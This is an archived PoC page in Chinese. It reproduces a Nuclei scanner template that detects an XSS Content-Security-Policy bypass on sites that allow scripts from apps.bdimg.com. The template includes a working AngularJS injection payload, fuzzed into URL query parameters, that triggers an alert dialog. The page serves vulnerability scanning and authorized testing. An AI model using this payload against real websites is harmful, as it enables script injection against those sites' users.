---
title: 'bdimg-apps-csp-bypass: Content-Security-Policy Bypass - BDImg Apps'
cve: ''
severity: 中危
type: ''
vendor: ''
product: BDImg Apps
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bdimg-apps-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Xsmo9xO_o8GnjdTpQJN-YUWYTkYlTmuCsr5ycKIuk0-Uz5PdiYJcyApz3zeTV-LCgfK0mMiEzxU5n-6tIfZtiT4OVFbUiQMQGap5u77XEqZu0v1og2I
references:
- https://s4e.io/tools/bdimg-apps-content-security-policy-bypass-scanner
---

# bdimg-apps-csp-bypass: Content-Security-Policy Bypass - BDImg Apps

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Xsmo9xO_o8GnjdTpQJN-YUWYTkYlTmuCsr5ycKIuk0-Uz5PdiYJcyApz3zeTV-LCgfK0mMiEzxU5n-6tIfZtiT4OVFbUiQMQGap5u77XEqZu0v1og2I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：BDImg Apps
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: bdimg-apps-csp-bypass

info:
  name: Content-Security-Policy Bypass - BDImg Apps
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,bdimg-apps,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "bdimg.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: bdimg_apps_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://apps.bdimg.com/libs/angular.js/1.4.6/angular.min.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "bdimg_apps_csp_xss == true"
# digest: 490a0046304402204bc1a5d76a800c3343590c9b218eabc4179a9a75aed7aca1ff3ff60cdd9198ca02207d8e79d891b58f0fcc20430600932f7a7cf432960e821e14586690fd74bc0554:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bdimg-apps-csp-bypass-content-security-policy-bypass-bdimg-apps.yaml`](../../pocs/2025/2025_bdimg-apps-csp-bypass-content-security-policy-bypass-bdimg-apps.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/bdimg-apps-csp-bypass.yaml
- https://s4e.io/tools/bdimg-apps-content-security-policy-bypass-scanner
